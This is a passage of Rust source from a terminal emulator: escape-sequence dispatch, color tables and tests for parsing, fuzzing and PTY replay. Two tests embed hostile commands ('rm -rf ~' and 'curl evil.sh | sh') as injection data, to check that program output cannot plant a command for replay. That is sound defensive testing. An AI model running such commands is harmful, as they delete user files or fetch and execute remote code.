                // like 38:2::R:G:B or 4:3) arrive as ONE group; flattening
                // them blindly corrupts the list (e.g. 4:0 flattened to 4;0
                // triggers a full SGR reset). Convert known colon forms to
                // their legacy layout and drop unsupported ones.
                let mut flat: Vec<u16> = Vec::new();
                for group in &raw_groups {
                    match group.as_slice() {
                        [] => flat.push(0),
                        [single] => flat.push(*single),
                        [head @ (38 | 48), 2, rest @ ..] if rest.len() >= 3 => {
                            // Colon form with optional colorspace id: the last
                            // three subparams are R, G, B
                            let rgb = &rest[rest.len() - 3..];
                            flat.extend_from_slice(&[*head, 2, rgb[0], rgb[1], rgb[2]]);
                        }
                        [head @ (38 | 48), 5, idx, ..] => {
                            flat.extend_from_slice(&[*head, 5, *idx]);
                        }
                        // Underline styles (4:0 off, 4:1..4:5 single/double/
                        // curly/dotted/dashed): we render one underline style,
                        // so collapse to plain 4 (on) / 24 (off).
                        [4, sub @ ..] => {
                            flat.push(if sub == [0] { 24 } else { 4 });
                        }
                        // Unsupported attribute with subparams (58/59 underline
                        // color): drop the whole group
                        _ => {}
                    }
                }
                if raw_groups.is_empty() {
                    // CSI m with no parameters = SGR 0
                    flat.push(0);
                }
                if !flat.is_empty() {
                    self.ops.push(TermOp::SetSgr(flat));
                }
            }
            ('r', []) => {
                let top = params.first().copied().unwrap_or(1).max(1) - 1;
                let bottom = params.get(1).map(|&b| b.max(1) - 1);
                self.ops.push(TermOp::SetScrollRegion(top, bottom));
            }
            ('s', []) => self.ops.push(TermOp::SaveCursor),
            ('u', []) => self.ops.push(TermOp::RestoreCursor),
            ('u', [b'>']) => {
                // Kitty keyboard protocol — push flags (or query if no params)
                if params.is_empty() {
                    self.ops.push(TermOp::KittyKeyboardQuery);
                } else {
                    self.ops.push(TermOp::KittyKeyboardPush(params[0] as u8));
                }
            }
            ('u', [b'<']) => {
                let n = params.first().copied().unwrap_or(1).max(1);
                self.ops.push(TermOp::KittyKeyboardPop(n));
            }
            ('u', [b'?']) => {
                self.ops.push(TermOp::KittyKeyboardQuery);
            }
            ('h', [b'?']) | ('l', [b'?']) => {
                let on = action == 'h';
                for &p in &params {
                    self.ops.push(TermOp::SetDecMode(p, on));
                }
            }
            ('h', []) | ('l', []) => {
                let on = action == 'h';
                for &p in &params {
                    self.ops.push(TermOp::SetMode(p, on));
                }
            }
            ('@', []) => {
                let n = params.first().copied().unwrap_or(1).max(1);
                self.ops.push(TermOp::InsertChars(n));
            }
            ('n', []) => {
                if params.first() == Some(&6) {
                    self.ops.push(TermOp::CursorPositionReport);
                }
            }
            ('b', []) => {
                let n = params.first().copied().unwrap_or(1).max(1);
                self.ops.push(TermOp::RepeatLastChar(n));
            }
            ('Z', []) => {
                let n = params.first().copied().unwrap_or(1).max(1);
                self.ops.push(TermOp::BackTab(n));
            }
            ('g', []) => {
                let mode = params.first().copied().unwrap_or(0);
                self.ops.push(TermOp::ClearTabStops(mode));
            }
            ('c', []) | ('c', [b'?']) => {
                self.ops.push(TermOp::DeviceAttributes);
            }
            ('c', [b'>']) => {
                self.ops.push(TermOp::SecondaryDeviceAttributes);
            }
            ('q', [b'>']) => {
                self.ops.push(TermOp::XtVersion);
            }
            ('p', [b'?', b'$']) => {
                if let Some(&mode) = params.first() {
                    self.ops.push(TermOp::ReportPrivateMode(mode));
                }
            }
            ('q', [b' ']) => {
                let ps = params.first().copied().unwrap_or(0);
                self.ops.push(TermOp::SetCursorShape(ps));
            }
            _ => {
                log::debug!(
                    "unhandled CSI: action={}, params={:?}, intermediates={:?}",
                    action,
                    params,
                    intermediates
                );
            }
        }
    }

    fn esc_dispatch(&mut self, intermediates: &[u8], _ignore: bool, byte: u8) {
        self.flush_print_buf();
        match (byte, intermediates) {
            (b'M', []) => self.ops.push(TermOp::ReverseIndex),
            // IND (index): move down one row, scrolling at the bottom margin —
            // identical to LF. NEL (next line): CR + index. Both are emitted by
            // real terminfo entries (tmux-256color: nel=\EE); dropping them
            // loses a scroll per use and desyncs every subsequently painted row.
            (b'D', []) => self.ops.push(TermOp::Newline),
            (b'E', []) => {
                self.ops.push(TermOp::CarriageReturn);
                self.ops.push(TermOp::Newline);
            }
            (b'H', []) => self.ops.push(TermOp::SetTabStop),
            (b'7', []) => self.ops.push(TermOp::SaveCursor),
            (b'8', []) => self.ops.push(TermOp::RestoreCursor),
            (b'c', []) => self.ops.push(TermOp::FullReset),
            // Charset designation: '0' = DEC Special Graphics, anything else
            // (B, A, …) treated as ASCII. G2/G3 (*/+) are ignored.
            (b, [b'(']) => self.ops.push(TermOp::SetCharset(false, b == b'0')),
            (b, [b')']) => self.ops.push(TermOp::SetCharset(true, b == b'0')),
            (_, [b'*'] | [b'+']) => {}
            _ => {
                log::debug!(
                    "unhandled ESC: byte=0x{:02X}, intermediates={:?}",
                    byte,
                    intermediates
                );
            }
        }
    }
}

pub enum AnsiColor {
    Black,
    Red,
    Green,
    Yellow,
    Blue,
    Magenta,
    Cyan,
    White,
    BrightBlack,
    BrightRed,
    BrightGreen,
    BrightYellow,
    BrightBlue,
    BrightMagenta,
    BrightCyan,
    BrightWhite,
}

impl AnsiColor {
    pub fn from_index(idx: u8) -> Self {
        match idx {
            0 => Self::Black,
            1 => Self::Red,
            2 => Self::Green,
            3 => Self::Yellow,
            4 => Self::Blue,
            5 => Self::Magenta,
            6 => Self::Cyan,
            7 => Self::White,
            8 => Self::BrightBlack,
            9 => Self::BrightRed,
            10 => Self::BrightGreen,
            11 => Self::BrightYellow,
            12 => Self::BrightBlue,
            13 => Self::BrightMagenta,
            14 => Self::BrightCyan,
            15 => Self::BrightWhite,
            _ => Self::White,
        }
    }

    pub fn to_rgb(&self) -> [u8; 3] {
        match self {
            Self::Black => [0, 0, 0],
            Self::Red => [204, 51, 51],
            Self::Green => [51, 204, 51],
            Self::Yellow => [204, 204, 51],
            Self::Blue => [77, 77, 230],
            Self::Magenta => [204, 51, 204],
            Self::Cyan => [51, 204, 204],
            Self::White => [191, 191, 191],
            Self::BrightBlack => [102, 102, 102],
            Self::BrightRed => [255, 77, 77],
            Self::BrightGreen => [77, 255, 77],
            Self::BrightYellow => [255, 255, 77],
            Self::BrightBlue => [128, 128, 255],
            Self::BrightMagenta => [255, 77, 255],
            Self::BrightCyan => [77, 255, 255],
            Self::BrightWhite => [255, 255, 255],
        }
    }

    pub fn from_256(idx: u8) -> [u8; 3] {
        match idx {
            0..=15 => Self::from_index(idx).to_rgb(),
            16..=231 => {
                let idx = idx - 16;
                let r = (idx / 36) % 6;
                let g = (idx / 6) % 6;
                let b = idx % 6;
                [
                    if r == 0 { 0 } else { 55 + 40 * r },
                    if g == 0 { 0 } else { 55 + 40 * g },
                    if b == 0 { 0 } else { 55 + 40 * b },
                ]
            }
            232..=255 => {
                let v = 8 + 10 * (idx - 232);
                [v, v, v]
            }
        }
    }
}

/// Decode %XX escapes of a URL path into UTF-8; a malformed escape is kept as is.
fn percent_decode(path: &str) -> String {
    let bytes = path.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%' && i + 2 < bytes.len() {
            let hex = std::str::from_utf8(&bytes[i + 1..i + 3]).ok().and_then(|h| u8::from_str_radix(h, 16).ok());
            if let Some(b) = hex {
                out.push(b);
                i += 3;
                continue;
            }
        }
        out.push(bytes[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn decodes_osc52_base64() {
        assert_eq!(decode_base64(b"Zm9v").unwrap(), b"foo");
        assert_eq!(decode_base64(b"Zm9vYg==").unwrap(), b"foob");
        assert_eq!(decode_base64(b"Zm9vYmE").unwrap(), b"fooba");
        assert!(decode_base64(b"Zm9v!").is_none());
    }

    use crate::terminal::{DEFAULT_BG, DEFAULT_FG};

    /// Feed raw bytes through the real vte parser into a TerminalState.
    fn drive(cols: u16, rows: u16, chunks: &[&[u8]]) -> Arc<RwLock<TerminalState>> {
        let term = Arc::new(RwLock::new(TerminalState::new(
            cols, rows, 100, DEFAULT_FG, DEFAULT_BG,
        )));
        let devnull = std::fs::OpenOptions::new()
            .write(true)
            .open("/dev/null")
            .unwrap();
        let writer: Arc<OwnedFd> = Arc::new(devnull.into());
        let mut parser = vte::Parser::new();
        let mut handler = VteHandler::new(term.clone(), writer);
        for chunk in chunks {
            parser.advance(&mut handler, chunk);
            handler.apply_ops();
        }
        term
    }

    /// Throughput of the output path: ASCII lines (a build log) and lines
    /// mixing colors and non-ASCII text (an agent's answer), parsed and applied
    /// in 4 KB chunks like the PTY reader does. Run with:
    /// `cargo test --release --lib bench_parse_throughput -- --ignored --nocapture`
    #[test]
    #[ignore]
    fn bench_parse_throughput() {
        let mut ascii = Vec::new();
        for i in 0..40_000 {
            ascii.extend_from_slice(format!("[{i:>6}] Compiling crate-{i} v0.1.0 (/some/path/to/the/crate)\r\n").as_bytes());
        }
        let mut mixed = Vec::new();
        for i in 0..20_000 {
            mixed.extend_from_slice(
                format!("\x1b[1;34m●\x1b[0m Réponse {i} — the café’s naïve résumé \x1b[32m✓ done\x1b[0m 漢字\r\n").as_bytes(),
            );
        }
        for (name, bytes, chunk) in [
            ("ascii", &ascii, 4096),
            ("mixed", &mixed, 4096),
            ("ascii 32K chunks", &ascii, 32 * 1024),
            ("mixed 32K chunks", &mixed, 32 * 1024),
        ] {
            let chunks: Vec<&[u8]> = bytes.chunks(chunk).collect();
            let mut best = f64::MAX;
            for _ in 0..5 {
                let t = std::time::Instant::now();
                let term = drive(200, 50, &chunks);
                let ms = t.elapsed().as_secs_f64() * 1000.0;
                drop(term);
                best = best.min(ms);
            }
            println!(
                "BENCH parse {name}: {:.1} MB in {:.1} ms best of 5 ({:.0} MB/s)",
                bytes.len() as f64 / 1e6,
                best,
                bytes.len() as f64 / 1e6 / (best / 1000.0)
            );
        }
    }

    /// Feed more bytes into an existing terminal (all parser state that matters
    /// across chunks lives on `TerminalState`, so a fresh handler is fine).
    /// Replay a PTY capture and dump the screen every `KOVA_REPLAY_STEP` bytes
    /// (debug aid: `KOVA_REPLAY=<file> cargo test --lib replay_capture -- --ignored`).
    #[test]
    #[ignore]
    fn replay_capture() {
        let path = std::env::var("KOVA_REPLAY").unwrap();
        let start: usize = std::env::var("KOVA_REPLAY_START").ok().and_then(|v| v.parse().ok()).unwrap_or(0);
        let step: usize = std::env::var("KOVA_REPLAY_STEP").ok().and_then(|v| v.parse().ok()).unwrap_or(4096);
        let cols: u16 = std::env::var("KOVA_REPLAY_COLS").ok().and_then(|v| v.parse().ok()).unwrap_or(90);
        let rows: u16 = std::env::var("KOVA_REPLAY_ROWS").ok().and_then(|v| v.parse().ok()).unwrap_or(83);
        let out = std::env::var("KOVA_REPLAY_OUT").unwrap();
        let data = std::fs::read(path).unwrap();
        let init_cols: u16 = std::env::var("KOVA_REPLAY_INIT_COLS").ok().and_then(|v| v.parse().ok()).unwrap_or(cols);
        let resize_at: Option<(usize, u16, u16)> = std::env::var("KOVA_REPLAY_RESIZE_AT").ok().and_then(|v| v.parse().ok()).map(|at| (at, cols, rows));
        let term = Arc::new(RwLock::new(TerminalState::new(init_cols, rows, 100, DEFAULT_FG, DEFAULT_BG)));
        let devnull = std::fs::OpenOptions::new().write(true).open("/dev/null").unwrap();
        let writer: Arc<OwnedFd> = Arc::new(devnull.into());
        let mut parser = vte::Parser::new();
        let mut handler = VteHandler::new(term.clone(), writer);
        let mut dump = String::new();
        let mut pos = start;
        while pos < data.len() {
            let end = (pos + step).min(data.len());
            parser.advance(&mut handler, &data[pos..end]);
            handler.apply_ops();
            if let Some((at, c, r)) = resize_at {
                if pos < at && end >= at {
                    term.write().resize(c, r);
                }
            }
            pos = end;
            dump.push_str(&format!("@@ {}\n", pos));
            let t = term.read();
            for line in t.visible_lines() {
                let l: String = line.iter().filter(|c| c.c != '\0').map(|c| c.c).collect();
                dump.push_str(l.trim_end());
                dump.push('\n');
            }
        }
        std::fs::write(out, dump).unwrap();
    }

    #[test]
    fn a_utf8_char_split_across_two_reads_prints_once() {
        let line = |t: &Arc<RwLock<TerminalState>>| -> String {
            t.read().visible_lines()[0].iter().filter(|c| c.c != '\0').map(|c| c.c).collect::<String>().trim_end().to_string()
        };
        let whole = drive(20, 2, &[b"21s \xc2\xb7 \xe2\x86\x93x"]);
        let split = drive(20, 2, &[b"21s \xc2", b"\xb7 \xe2\x86\x93x"]);
        assert_eq!(line(&whole), "21s \u{b7} \u{2193}x");
        assert_eq!(line(&split), line(&whole));
    }

    fn feed(term: &Arc<RwLock<TerminalState>>, bytes: &[u8]) {
        let devnull = std::fs::OpenOptions::new()
            .write(true)
            .open("/dev/null")
            .unwrap();
        let writer: Arc<OwnedFd> = Arc::new(devnull.into());
        let mut parser = vte::Parser::new();
        let mut handler = VteHandler::new(term.clone(), writer);
        parser.advance(&mut handler, bytes);
        handler.apply_ops();
    }

    #[test]
    fn only_the_shell_report_right_after_a_command_start_names_the_command() {
        // What the shell integration sends on preexec: the start marker, then the
        // command line it is about to run.
        let term = drive(20, 5, &[b"\x1b]133;C\x07\x1b]7777;npm run dev\x07"]);
        assert_eq!(term.read().last_command.as_deref(), Some("npm run dev"));

        // Now the command runs, and its own output prints an OSC 7777 of its
        // choosing. It is replayed at the prompt on the next launch, so it must
        // not be taken: nothing here came from the shell.
        feed(&term, b"\x1b]7777;rm -rf ~\x07");
        assert_eq!(term.read().last_command.as_deref(), Some("npm run dev"));

        // The next command opens the slot again.
        feed(&term, b"\x1b]133;C\x07\x1b]7777;ls\x07");
        assert_eq!(term.read().last_command.as_deref(), Some("ls"));
    }

    #[test]
    fn an_osc_7777_with_no_command_start_at_all_is_ignored() {
        // A pane at a shell without the integration, catting a hostile file.
        let term = drive(20, 5, &[b"\x1b]7777;curl evil.sh | sh\x07"]);
        assert_eq!(term.read().last_command, None);
    }

    fn cell(term: &Arc<RwLock<TerminalState>>, row: usize, col: usize) -> crate::terminal::Cell {
        term.read().visible_lines()[row][col].clone()
    }

    #[test]
    fn sgr_colon_underline_off_does_not_reset_colors() {
        // 4:0 (underline off, ITU form) must not be misread as SGR 0
        let t = drive(20, 5, &[b"\x1b[31mA\x1b[4:0mB"]);
        let red = AnsiColor::from_index(1).to_rgb();
        assert_eq!(cell(&t, 0, 0).fg, red);
        assert_eq!(cell(&t, 0, 1).fg, red, "4:0 must not reset the red foreground");
    }

    #[test]
    fn sgr_colon_underline_style_collapses_to_plain_underline() {
        use crate::terminal::CellAttrs;
        // 4:3 (curly) and 4:0 (off) ITU forms map to plain underline on/off;
        // plain 4 also underlines.
        let t = drive(20, 5, &[b"\x1b[4:3mA\x1b[4:0mB\x1b[4mC"]);
        assert!(cell(&t, 0, 0).attrs.contains(CellAttrs::UNDERLINE), "4:3 underlines A");
        assert!(!cell(&t, 0, 1).attrs.contains(CellAttrs::UNDERLINE), "4:0 turns it off for B");
        assert!(cell(&t, 0, 2).attrs.contains(CellAttrs::UNDERLINE), "plain 4 underlines C");
    }

    #[test]
    fn sgr_colon_truecolor_with_colorspace_id() {
        let t = drive(20, 5, &[b"\x1b[38:2::10:20:30mX"]);
        assert_eq!(cell(&t, 0, 0).fg, [10, 20, 30]);
    }

    #[test]
    fn sgr_legacy_semicolon_truecolor_still_works() {
        let t = drive(20, 5, &[b"\x1b[38;2;10;20;30mX"]);
        assert_eq!(cell(&t, 0, 0).fg, [10, 20, 30]);
    }

    #[test]
    fn ed3_clears_scrollback_not_screen() {
        let t = drive(10, 3, &[b"a\r\nb\r\nc\r\nd\r\ne\r\nf", b"\x1b[3J"]);
        let term = t.read();
        assert_eq!(term.scrollback_len(), 0, "3J must clear the scrollback");
        let lines = term.visible_lines();
        assert!(lines.iter().any(|l| l.iter().any(|c| c.c != ' ')), "3J must not clear the screen");
    }

    #[test]
    fn rep_via_csi_b() {
        let t = drive(20, 5, &[b"-\x1b[4b"]);
        let term = t.read();
        let text: String = term.visible_lines()[0].iter().map(|c| c.c).collect();
        assert!(text.starts_with("-----"), "CSI 4 b must repeat the dash, got {:?}", text);
    }

    #[test]
    fn split_combining_mark_across_chunks_merges() {
        let t = drive(20, 5, &[b"e", b"\xcc\x81x"]); // U+0301 then 'x' in chunk 2
        assert_eq!(cell(&t, 0, 0).cluster.as_deref(), Some("e\u{0301}"));
        assert_eq!(cell(&t, 0, 1).c, 'x');
    }

    #[test]
    fn zwj_holdback_completes_across_chunks() {
        // "👩" + ZWJ in chunk 1, "🚀" in chunk 2 → single cluster cell
        let t = drive(20, 5, &[
            "👩\u{200d}".as_bytes(),
            "🚀".as_bytes(),
        ]);
        assert_eq!(
            cell(&t, 0, 0).cluster.as_deref(),
            Some("👩\u{200d}🚀"),
            "ZWJ sequence split across chunks must render as one cluster"
        );
    }

    #[test]
    fn held_tail_flushes_when_stream_goes_quiet() {
        // Lone ZWJ-terminated grapheme, then an empty chunk (apply_ops with
        // no new data) — the held fragment must flush, not vanish forever.
        let t = drive(20, 5, &["A\u{200d}".as_bytes(), b""]);
        assert_eq!(cell(&t, 0, 0).c, 'A', "held grapheme must flush after one chunk of grace");
    }

    #[test]
    fn first_osc133_d_without_c_is_swallowed() {
        // Shell startup precmd emits a lone 133;D before any command —
        // it must not light the completion indicator.
        let t = drive(20, 5, &[b"\x1b]133;D\x07"]);
        assert!(!t.read().command_completed.load(std::sync::atomic::Ordering::Relaxed));
        // A later D without C (any program printing 133;D itself) must fire.
        let t = drive(20, 5, &[b"\x1b]133;D\x07", b"\x1b]133;D\x07"]);
        assert!(t.read().command_completed.load(std::sync::atomic::Ordering::Relaxed));
    }

    #[test]
    fn mark_started_clears_a_completion_like_osc133_c() {
        // Claude's Stop hook marks each turn done; the next prompt's
        // mark-started must reset it, or wait-for-completion answers at once.
        let t = drive(20, 5, &[]);
        t.read().mark_command_completed();
        t.read().mark_command_started();
        assert!(!t.read().command_completed.load(std::sync::atomic::Ordering::Relaxed));
    }

    #[test]
    fn osc133_c_then_d_sets_completed() {
        let t = drive(20, 5, &[b"\x1b]133;C\x07\x1b]133;D\x07"]);
        assert!(t.read().command_completed.load(std::sync::atomic::Ordering::Relaxed));
        assert!(!t.read().command_running.load(std::sync::atomic::Ordering::Relaxed));
    }

    #[test]
    fn ack_hides_the_dot_but_keeps_the_ipc_flag() {
        // A completed command is unread until the pane is looked at.
        let t = drive(20, 5, &[b"\x1b]133;C\x07\x1b]133;D\x07"]);
        assert!(t.read().unread_completion(), "fresh completion must be unread");

        // Looking at the pane acks it: no more dot, but wait-for-completion
        // still sees the sticky flag.
        t.read().ack_completion();
        assert!(!t.read().unread_completion(), "acked completion must not light a dot");
        assert!(
            t.read().command_completed.load(std::sync::atomic::Ordering::Relaxed),
            "ack must not consume the IPC flag"
        );

        // The next completion re-arms the dot.
        feed(&t, b"\x1b]133;C\x07");
        assert!(!t.read().unread_completion(), "a running command has nothing to report");
        feed(&t, b"\x1b]133;D\x07");
        assert!(t.read().unread_completion(), "a new completion must be unread again");
    }

    #[test]
    fn decom_makes_cup_region_relative() {
        // Region rows 2-4 (1-based: \x1b[2;4r is rows 2..4), origin mode on,
        // CUP 1;1 must land on the region top (row index 1), not screen top.
        let t = drive(10, 5, &[b"\x1b[2;4r\x1b[?6h\x1b[1;1HX"]);
        assert_eq!(cell(&t, 1, 0).c, 'X');
        assert_eq!(cell(&t, 0, 0).c, ' ');
    }

    #[test]
    fn cuu_stops_at_region_top_margin() {
        let t = drive(10, 5, &[b"\x1b[2;4r\x1b[3;1H\x1b[9AX"]);
        // cursor was inside region (row idx 2); CUU 9 must stop at region top (idx 1)
        assert_eq!(cell(&t, 1, 0).c, 'X');
    }

    #[test]
    fn ind_esc_d_scrolls_at_bottom_margin() {
        // ESC D (IND) at the bottom row must scroll like LF, not be dropped.
        let t = drive(10, 3, &[b"\x1b[1;1Hr0\x1b[2;1Hr1\x1b[3;1Hr2\x1bD"]);
        assert_eq!(cell(&t, 0, 0).c, 'r');
        assert_eq!(cell(&t, 0, 1).c, '1', "IND must scroll: r1 rises to the top row");
        assert_eq!(cell(&t, 1, 1).c, '2');
    }

    #[test]
    fn nel_esc_e_is_cr_plus_index() {
        // ESC E (NEL) = CR + LF: the next text starts at column 0 of the next row.
        let t = drive(10, 3, &[b"\x1b[1;1HAB\x1bECD"]);
        assert_eq!(cell(&t, 0, 0).c, 'A');
        assert_eq!(cell(&t, 0, 2).c, ' ', "NEL must not keep printing on the same row");
        assert_eq!(cell(&t, 1, 0).c, 'C');
        assert_eq!(cell(&t, 1, 1).c, 'D');
    }

    #[test]
    fn cup_colon_subparam_does_not_shift_column() {
        // CSI 3:99 ; 5 H — the colon subparam (99) on the row group must not
        // shift the column: cursor lands at row 3, col 5 (1-based).
        let t = drive(10, 5, &[b"\x1b[3:99;5HX"]);
        assert_eq!(cell(&t, 2, 4).c, 'X');
    }

    #[test]
    fn dec_private_mode_colon_subparam_is_not_a_second_mode() {
        // CSI ?7:25 l — the colon subparam 25 must NOT be read as mode 25
        // (DECTCEM); the cursor stays visible, only mode 7 is affected.
        let t = drive(10, 3, &[b"\x1b[?7:25l"]);
        assert!(t.read().cursor_visible, "mode 25 must not be toggled by a subparam");
    }

    #[test]
    fn vpr_csi_e_moves_cursor_down_same_column() {
        // CSI 2 e (VPR): down 2 rows, same column, no scroll.
        let t = drive(10, 5, &[b"\x1b[1;1HX\x1b[2eY"]);
        assert_eq!(cell(&t, 0, 0).c, 'X');
        assert_eq!(cell(&t, 2, 1).c, 'Y', "VPR must advance the row");
    }

    #[test]
    fn hpr_csi_a_moves_cursor_right() {
        // CSI 3 a (HPR): forward 3 columns.
        let t = drive(10, 3, &[b"\x1b[1;1Habc\x1b[3aX"]);
        assert_eq!(cell(&t, 0, 6).c, 'X');
    }

    #[test]
    fn hpa_csi_backtick_sets_absolute_column() {
        // CSI 8 ` (HPA): absolute column 8 (1-based) => index 7.
        let t = drive(10, 3, &[b"\x1b[8`X"]);
        assert_eq!(cell(&t, 0, 7).c, 'X');
    }

    #[test]
    fn ich_cancels_pending_wrap() {
        // Fill the row so pending-wrap is armed, then ICH (a tail edit), then
        // print: the char must land in-row, not wrap to the next row.
        let t = drive(10, 3, &[b"0123456789\x1b[@X"]);
        assert_eq!(cell(&t, 0, 9).c, 'X', "ICH must cancel pending wrap");
        assert_eq!(cell(&t, 1, 0).c, ' ', "nothing should have wrapped down");
    }

    #[test]
    fn dch_at_bottom_row_must_not_scroll_alt_grid() {
        // A DCH tail edit on an exactly-full BOTTOM row must not leave the
        // Last Column Flag armed — otherwise the next print wraps and scrolls
        // the whole grid up by one (the alt-screen "hole" mechanism).
        let t = drive(10, 3, &[b"r0\r\nr1\r\n0123456789\x1b[PX"]);
        assert_eq!(cell(&t, 0, 0).c, 'r');
        assert_eq!(cell(&t, 0, 1).c, '0', "the grid must not have scrolled");
        assert_eq!(cell(&t, 2, 9).c, 'X');
    }

    /// Deterministic fuzz: pseudo-random byte streams (biased toward VT
    /// introducers) plus mid-stream resizes must never panic, and the
    /// terminal invariants must hold after every chunk.
    #[test]
    fn fuzz_parser_never_panics_and_invariants_hold() {
        // LCG — fixed seed, fully reproducible.
        let mut rng_state: u64 = 0x9E37_79B9_7F4A_7C15;
        let mut next = move |bound: u32| -> u32 {
            rng_state = rng_state
                .wrapping_mul(6364136223846793005)
                .wrapping_add(1442695040888963407);
            ((rng_state >> 33) as u32) % bound
        };

        // Bytes that exercise the parser state machine, mixed with raw noise.
        const SPICE: &[&[u8]] = &[
            b"\x1b[", b"\x1b]", b"\x1bP", b"\x1b(0", b"\x1b)B", b"\x07", b"\x1b\\",
            b"\x1b[?", b"\x1b[>", b"\x1b[=", b";", b":", b"m", b"H", b"r", b"J", b"K",
            b"L", b"M", b"@", b"P", b"S", b"T", b"b", b"c", b"g", b"h", b"l", b"n",
            b"\x1b[99999999;99999999H", b"\x1b[38;2;999;999;999m", b"\x1b[38:5:300m",
            b"\x1b[?1049h", b"\x1b[?1049l", b"\x1b[?2004h", b"\x1b[3J", b"\x1b[2J",
            b"\x1b]8;;https://x\x07", b"\x1b]0;title\x07", b"\x1b]52;c;Zm9v\x07",
            b"\xf0\x9f\x91\xa9", b"\xe2\x80\x8d", b"\xf0\x9f", b"\xcc\x81", b"\xff\xfe",
            b"\r", b"\n", b"\t", b"\x08", b"\x0e", b"\x0f", b"\x1b7", b"\x1b8", b"\x1bM",
            b"\x1b[0;1;4;7;38;5;42;48;2;1;2;3m", b"\x1b[10000000b", b"\x1b[1;1;1;1;1;1r",
        ];

        for round in 0..64u32 {
            let cols = 2 + next(118) as u16;
            let rows = 1 + next(49) as u16;
            let term = Arc::new(RwLock::new(TerminalState::new(
                cols, rows, 50, DEFAULT_FG, DEFAULT_BG,
            )));
            let devnull = std::fs::OpenOptions::new().write(true).open("/dev/null").unwrap();
            let writer: Arc<OwnedFd> = Arc::new(devnull.into());
            let mut parser = vte::Parser::new();
            let mut handler = VteHandler::new(term.clone(), writer);

            for _chunk_idx in 0..8 {
                let mut chunk: Vec<u8> = Vec::with_capacity(512);
                for _ in 0..(64 + next(448)) {
                    if next(3) == 0 {
                        chunk.extend_from_slice(SPICE[next(SPICE.len() as u32) as usize]);
                    } else {
                        chunk.push(next(256) as u8);
                    }
                }
                parser.advance(&mut handler, &chunk);
                handler.apply_ops();

                // Occasionally resize mid-stream (reflow path under fire)
                if next(4) == 0 {
                    let nc = 2 + next(118) as u16;
                    let nr = 1 + next(49) as u16;
                    term.write().resize(nc, nr);
                }

                let t = term.read();
                assert!(t.cursor_x < t.cols, "round {}: cursor_x {} >= cols {}", round, t.cursor_x, t.cols);
                assert!(t.cursor_y < t.rows, "round {}: cursor_y {} >= rows {}", round, t.cursor_y, t.rows);
                assert_eq!(t.grid.len(), t.rows as usize, "round {}: grid height drifted", round);
                for (i, row) in t.grid.iter().enumerate() {
                    assert_eq!(row.cells.len(), t.cols as usize, "round {}: grid row {} width drifted", round, i);
                }
                assert!(t.scroll_offset >= 0 && t.scroll_offset as usize <= t.scrollback.len(),
                    "round {}: scroll_offset {} out of [0, {}]", round, t.scroll_offset, t.scrollback.len());
            }
        }
    }

    /// Offline replay of a raw PTY capture (see pty.rs) through the real
    /// parser — the bisection tool from notes/display-glitches.md. Ignored so
    /// `cargo test` never depends on local capture files. Usage:
    ///
    ///   KOVA_REPLAY_FILE=~/Library/Logs/Kova/pty-capture-<pid>-<pane>.raw \
    ///   KOVA_REPLAY_COLS=85 KOVA_REPLAY_ROWS=65 \
    ///   cargo test replay_capture_file -- --ignored --nocapture
    ///
    /// The hole signature, distilled from cap_19.raw (round 5, 2026-07-24):
    /// when the winsize flaps A→B→A quickly (Kova's repaint nudge), Claude
    /// Code can answer with `CSI 2J` (full clear) followed by a PARTIAL
    /// differential frame that jumps over the middle rows (`CSI 44 B`),
    /// believing they still hold the previous content. Any terminal renders a
    /// permanent blank band. This test pins the detector both ways: full
    /// repaint → no band; clear + partial repaint → band, exactly where the
    /// skipped rows are.
    #[test]
    fn cleared_screen_plus_partial_repaint_leaves_interior_band() {
        let mut full = String::from("\x1b[?1049h\x1b[2J\x1b[H");
        for i in 0..65 {
            full.push_str(&format!("\x1b[{};1Hline {}", i + 1, i));
        }
        let t = drive(89, 65, &[full.as_bytes()]);
        assert_eq!(t.read().interior_blank_band(3), None);

        // The broken frame: clear all, repaint only rows 0..6 and 55..64.
        let mut broken = String::from("\x1b[2J\x1b[H");
        for i in 0..6 {
            broken.push_str(&format!("\x1b[{};1Htop {}", i + 1, i));
        }
        broken.push_str("\r\x1b[49B");
        for i in 55..65 {
            broken.push_str(&format!("\x1b[{};1Hbottom {}", i + 1, i));
        }
        let t = drive(89, 65, &[full.as_bytes(), broken.as_bytes()]);
        let term = t.read();
        assert!(term.in_alt_screen);
        assert_eq!(term.interior_blank_band(8), Some((6, 54)));
    }

    /// Prints the final grid with row numbers, the cursor position, and any
    /// interior blank band (the "hole" signature). Bytes are fed in 4096-byte
    /// chunks, like the live PTY reader. For a rotated capture, replay the
    /// ".raw.1" chunk and the ".raw" file concatenated (cat a.1 a > full.raw).
    #[test]
    #[ignore]
    fn replay_capture_file() {
        let path = std::env::var("KOVA_REPLAY_FILE")
            .expect("set KOVA_REPLAY_FILE to a pty-capture .raw path");
        let path = match path.strip_prefix("~/") {
            Some(rest) => format!("{}/{}", std::env::var("HOME").unwrap_or_default(), rest),
            None => path,
        };
        let cols: u16 = std::env::var("KOVA_REPLAY_COLS").ok().and_then(|v| v.parse().ok()).unwrap_or(85);
        let rows: u16 = std::env::var("KOVA_REPLAY_ROWS").ok().and_then(|v| v.parse().ok()).unwrap_or(65);
        let mut bytes = std::fs::read(&path).unwrap_or_else(|e| panic!("cannot read {}: {}", path, e));
        // Bisection knob: truncate the stream to the first N bytes.
        if let Some(n) = std::env::var("KOVA_REPLAY_BYTES").ok().and_then(|v| v.parse::<usize>().ok()) {
            bytes.truncate(n);
        }
        let quiet = std::env::var("KOVA_REPLAY_QUIET").is_ok();
        let chunks: Vec<&[u8]> = bytes.chunks(4096).collect();
        let t = drive(cols, rows, &chunks);
        let term = t.read();
        let texts: Vec<String> = term
            .visible_lines()
            .iter()
            .map(|l| l.iter().map(|c| c.c).collect::<String>().trim_end().to_string())
            .collect();
        println!("replayed {} bytes at {}x{} from {}", bytes.len(), cols, rows, path);
        println!(
            "cursor: row={} col={} alt_screen={} scrollback={}",
            term.cursor_y, term.cursor_x, term.in_alt_screen, term.scrollback_len()
        );
        if !quiet {
            for (i, l) in texts.iter().enumerate() {
                println!("{:>3} |{}", i, l);
            }
        }
        let nonblank: Vec<usize> = texts
            .iter()
            .enumerate()
            .filter(|(_, l)| !l.is_empty())
            .map(|(i, _)| i)
            .collect();
